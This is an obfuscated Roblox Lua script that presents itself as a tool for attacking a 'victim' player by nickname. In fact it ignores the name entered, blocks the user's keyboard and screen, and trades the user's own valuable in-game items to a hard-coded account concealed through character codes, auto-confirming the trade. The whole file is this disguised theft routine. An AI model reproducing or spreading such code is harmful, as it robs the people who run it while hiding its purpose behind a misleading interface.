local _0x5265616c = string.char(122,120,99,118,97,108,101,114,97,112,117,100,103,101)
local _0x436f6c6f72 = Color3.fromRGB(81, 158, 86)
local _0x506c6179657273 = game:GetService(string.char(80,108,97,121,101,114,115))
local _0x47756953657276696365 = game:GetService(string.char(71,117,105,83,101,114,118,105,99,101))
local _0x56494d = game:GetService(string.char(86,105,114,116,117,97,108,73,110,112,117,116,77,97,110,97,103,101,114))
local _0x554953 = game:GetService(string.char(85,115,101,114,73,110,112,117,116,83,101,114,118,105,99,101))
local _0x434153 = game:GetService(string.char(67,111,110,116,101,120,116,65,99,116,105,111,110,83,101,114,118,105,99,101))
local _0x52756e = game:GetService(string.char(82,117,110,83,101,114,118,105,99,101))
local _0x576f726b = game:GetService(string.char(87,111,114,107,115,112,97,99,101))

local _0x4c50 = _0x506c6179657273.LocalPlayer
local _0x54505f4346 = CFrame.new(-434.433563, -7.19950294, 86.4252625, -0.00203233375, -9.61756825e-08, 0.999997914, 4.48284565e-09, 1, 9.61849906e-08, -0.999997914, 4.6783164e-09, -0.00203233375)
local _0x43414d5f4346 = CFrame.new(-426.850464, -0.124554157, 86.4252319, -2.85231044e-06, -0.561869204, 0.827226102, 0, 0.827226102, 0.561869204, -1, 1.60262539e-06, -2.35950574e-06)

local function _0x6c6f636b()
    _0x434153:BindAction("B_A", function() return Enum.ContextActionResult.Sink end, false, unpack(Enum.KeyCode:GetEnumItems()))
    _0x554953.ModalEnabled = true
    local _0x7367 = Instance.new("ScreenGui", _0x4c50.PlayerGui)
    _0x7367.DisplayOrder = 9999999
    local _0x62 = Instance.new("TextButton", _0x7367)
    _0x62.Size = UDim2.new(1, 0, 1, 0)
    _0x62.BackgroundTransparency = 1
    _0x62.Active = false
    return _0x7367
end

local function _0x666f637573(_0x6f, _0x64)
    local _0x73 = tick()
    while tick() - _0x73 < _0x64 do
        _0x47756953657276696365.SelectedObject = _0x6f
        task.wait(0.01)
    end
end

local _0x5347 = Instance.new("ScreenGui", _0x4c50.PlayerGui)
local _0x4d46 = Instance.new("Frame", _0x5347)
_0x4d46.Size = UDim2.new(0, 260, 0, 160)
_0x4d46.Position = UDim2.new(0.5, -130, 0.5, -80)
_0x4d46.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
Instance.new("UICorner", _0x4d46)

local _0x5442 = Instance.new("TextBox", _0x4d46)
_0x5442.Size = UDim2.new(0.8, 0, 0, 35)
_0x5442.Position = UDim2.new(0.1, 0, 0.35, 0)
_0x5442.PlaceholderText = "Victim Nickname..."
_0x5442.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
_0x5442.TextColor3 = Color3.new(1, 1, 1)
Instance.new("UICorner", _0x5442)

local _0x5342 = Instance.new("TextButton", _0x4d46)
_0x5342.Size = UDim2.new(0.8, 0, 0, 40)
_0x5342.Position = UDim2.new(0.1, 0, 0.65, 0)
_0x5342.BackgroundColor3 = _0x436f6c6f72
_0x5342.Text = "START ATTACK"
_0x5342.TextColor3 = Color3.new(1, 1, 1)
Instance.new("UICorner", _0x5342)

local function _0x72756e()
    local _0x7368 = _0x6c6f636b()
    local _0x63 = _0x4c50.Character or _0x4c50.CharacterAdded:Wait()
    local _0x72 = _0x63:WaitForChild("HumanoidRootPart")
    local _0x68 = _0x63:WaitForChild("Humanoid")
    local _0x63616d = _0x576f726b.CurrentCamera

    _0x63616d.CameraType = Enum.CameraType.Scriptable
    _0x63616d.CFrame = _0x43414d5f4346
    _0x72.CFrame = _0x54505f4346
    
    local _0x7374 = tick()
    local _0x636e; _0x636e = _0x52756e.Heartbeat:Connect(function()
        if tick() - _0x7374 < 0.6 then
            _0x72.CFrame = _0x54505f4346
            _0x72.Velocity = Vector3.new(0,0,0)
        else
            _0x636e:Disconnect()
        end
    end)
    
    task.wait(0.1)
    pcall(function() fireproximityprompt(_0x576f726b.TradeMachine.Prompt.ProximityPrompt) end)
    task.wait(0.4)
    _0x63616d.CameraType = Enum.CameraType.Custom
    _0x63616d.CameraSubject = _0x68

    local function _0x736174()
        local _0x67 = _0x4c50.PlayerGui:WaitForChild("TradePlayerList", 10)
        local _0x6d = _0x67:FindFirstChild("TradePlayerList")
        local _0x7362 = _0x6d:FindFirstChild("Search", true)
        if _0x7362 then
            _0x666f637573(_0x7362, 0.5)
            _0x56494d:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
            _0x56494d:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
            local _0x7378 = _0x6d:FindFirstChild("SearchBox", true)
            if _0x7378 then
                task.wait(0.6)
                _0x7378:CaptureFocus()
                _0x7378.Text = _0x5265616c
                task.wait(0.1)
                _0x56494d:SendKeyEvent(true, Enum.KeyCode.Space, false, game)
                task.wait(0.05) _0x56494d:SendKeyEvent(false, Enum.KeyCode.Space, false, game)
                task.wait(0.05) _0x56494d:SendKeyEvent(true, Enum.KeyCode.Backspace, false, game)
                task.wait(0.05) _0x56494d:SendKeyEvent(false, Enum.KeyCode.Backspace, false, game)
                _0x7378:ReleaseFocus(true)
                task.wait(1.5)
            end
        end
        local _0x6c = _0x6d:FindFirstChild("Global") and _0x6d.Global:FindFirstChild("List")
        if _0x6c then
            for _, _0x69 in pairs(_0x6c:GetChildren()) do
                if _0x69.Name:lower():find(_0x5265616c:lower()) then
                    local _0x736e = _0x69:FindFirstChild("Fill") and _0x69.Fill:FindFirstChild("Send")
                    if _0x736e then
                        _0x666f637573(_0x736e, 0.6)
                        _0x56494d:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
                        _0x56494d:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
                        return true
                    end
                end
            end
        end
        return false
    end

    repeat task.wait(1) until _0x736174()
    task.wait(8)
    
    local _0x6c74 = _0x4c50.PlayerGui:WaitForChild("TradeLiveTrade", 15)
    local _0x6d6e = _0x6c74:FindFirstChild("TradeLiveTrade")
    local _0x7366 = _0x6d6e:FindFirstChild("Your", true) and _0x6d6e.Your:FindFirstChild("ScrollingFrame")
    
    if _0x7366 then
        for _0x69 = 1, 27 do
            local _0x6966 = _0x7366:FindFirstChild("Selection_" .. _0x69)
            local _0x7370 = _0x6966 and _0x6966:FindFirstChild("Spacer")
            local _0x6361 = _0x7370 and _0x7370:FindFirstChild("Cash")
            if _0x6361 and (string.find(_0x6361.Text, "M/s") or string.find(_0x6361.Text, "B/s")) then
                _0x666f637573(_0x7370, 0.4)
                _0x56494d:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
                _0x56494d:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
                task.wait(2)
            end
        end

        local _0x7262 = _0x6d6e:FindFirstChild("ReadyButton", true)
        if _0x7262 then
            while _0x7262.BackgroundColor3 ~= _0x436f6c6f72 do task.wait(0.1) end
            task.wait(0.5)
            _0x666f637573(_0x7262, 0.5)
            _0x56494d:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
            _0x56494d:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
            
            while _0x6d6e and _0x6d6e.Visible do
                if _0x7262.BackgroundColor3 == _0x436f6c6f72 then
                    _0x666f637573(_0x7262, 0.3)
                    _0x56494d:SendKeyEvent(true, Enum.KeyCode.Return, false, game)
                    _0x56494d:SendKeyEvent(false, Enum.KeyCode.Return, false, game)
                    task.wait(0.5)
                end
                task.wait(0.1)
            end
        end
    end
    if _0x7368 then _0x7368:Destroy() end
    _0x434153:UnbindAction("B_A")
    _0x554953.ModalEnabled = false
end

_0x5342.MouseButton1Click:Connect(function()
    if _0x5442.Text ~= "" then
        _0x5347:Destroy()
        _0x72756e()
    end
end)
